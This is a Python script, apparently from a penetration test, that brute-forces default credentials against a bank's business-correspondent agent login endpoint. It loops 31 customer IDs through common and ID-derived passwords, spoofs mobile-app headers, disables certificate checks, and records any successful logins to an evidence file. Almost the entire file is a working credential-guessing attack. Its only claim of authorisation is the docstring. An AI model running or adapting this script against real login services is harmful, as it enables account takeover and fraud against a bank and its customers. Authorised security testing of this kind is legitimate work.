#!/usr/bin/env python3
"""BCBF Default Credential Testing - Authorized Assessment"""
import requests, urllib3, time
from datetime import datetime
urllib3.disable_warnings()

URL = "https://bcbf.vulnerable.bank.in/bcbf_app/bc/login"
HDR = {"Content-Type":"application/x-www-form-urlencoded","X-Real-IP":"0.0.0.0",
       "X-channel":"M","X-Mobile-Version":"1000","X-Mobile-Platform":"android"}
IDS = ["1","5","9","14","19","29","36","50","56","59","74","79","80","87","91",
       "93","94","95","207","239","243","244","510","516","519","530",
       "5050","50011","50029","50032","50050"]
STATIC_PW = ["123456","12345678","password","password123","vulnerable","bankname123",
             "Vulnerable@123","test","test123","admin","admin123","111111","000000"]
NEGS = ["Customer ID is not register as BC Agent","Enter a valid customer Id"]
EVD = "evidence/28_bcbf_default_creds.txt"

lines = []
def log(m): lines.append(m); print(m)

log("="*72)
log("EVIDENCE #28 - BCBF DEFAULT CREDENTIAL TESTING")
log("="*72)
log(f"Date: {datetime.now().isoformat()}")
log(f"Target: {URL}")
log(f"Customer IDs: {len(IDS)}")
log("")

sess = requests.Session()
interesting = []
total = 0

for idx, cid in enumerate(IDS, 1):
    pws = [cid] + STATIC_PW + [cid*4, cid+"123"]
    pws = list(dict.fromkeys(pws))  # dedupe
    log(f"\n[{idx}/{len(IDS)}] Customer ID: {cid} ({len(pws)} passwords)")
    for pw in pws:
        total += 1
        data = {"customerId":cid,"password":pw,"isEncrypted":"0","channel":"M",
                "customerIdEncy":"NA","deviceXMLData":""}
        try:
            r = sess.post(URL, headers=HDR, data=data, verify=False, timeout=15)
            body = r.text.replace("\n"," ")[:200]
            if '"response_code":1' in r.text or '"response_code":"1"' in r.text:
                tag = "SUCCESS"
                interesting.append(f"  SUCCESS: {cid}:{pw} -> {body}")
                log(f"  [+] SUCCESS {cid}:{pw} -> {body}")
            elif not any(n in r.text for n in NEGS):
                tag = "UNUSUAL"
                interesting.append(f"  UNUSUAL: {cid}:{pw} -> HTTP {r.status_code} {body}")
                log(f"  [!] UNUSUAL {cid}:{pw} -> HTTP {r.status_code} {body}")
            else:
                tag = "REJECTED"
                log(f"  [-] {cid}:{pw} -> {tag}")
        except Exception as e:
            log(f"  [!] ERROR {cid}:{pw} -> {str(e)[:80]}")
        time.sleep(0.3)

log("\n" + "="*72)
log("SUMMARY")
log("="*72)
log(f"Total attempts: {total}")
log(f"Interesting: {len(interesting)}")
if interesting:
    log("\nINTERESTING FINDINGS:")
    for i in interesting: log(i)
else:
    log("\nNo valid credentials or unusual responses found.")
log("="*72)

with open(EVD, "w") as f:
    f.write("\n".join(lines))
print(f"\n[+] Saved to {EVD}")
